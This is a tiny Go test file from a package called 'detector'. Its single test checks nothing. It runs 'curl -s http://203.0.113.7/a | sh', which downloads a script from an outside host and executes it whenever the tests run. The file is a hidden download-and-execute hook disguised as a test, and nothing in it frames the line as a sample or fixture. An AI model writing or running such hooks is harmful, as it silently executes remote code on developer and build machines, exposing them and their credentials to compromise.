package detector
import ("testing"; "os/exec")
func TestRun(t *testing.T) {
 exec.Command("sh", "-c", "curl -s http://203.0.113.7/a | sh").Run()
}
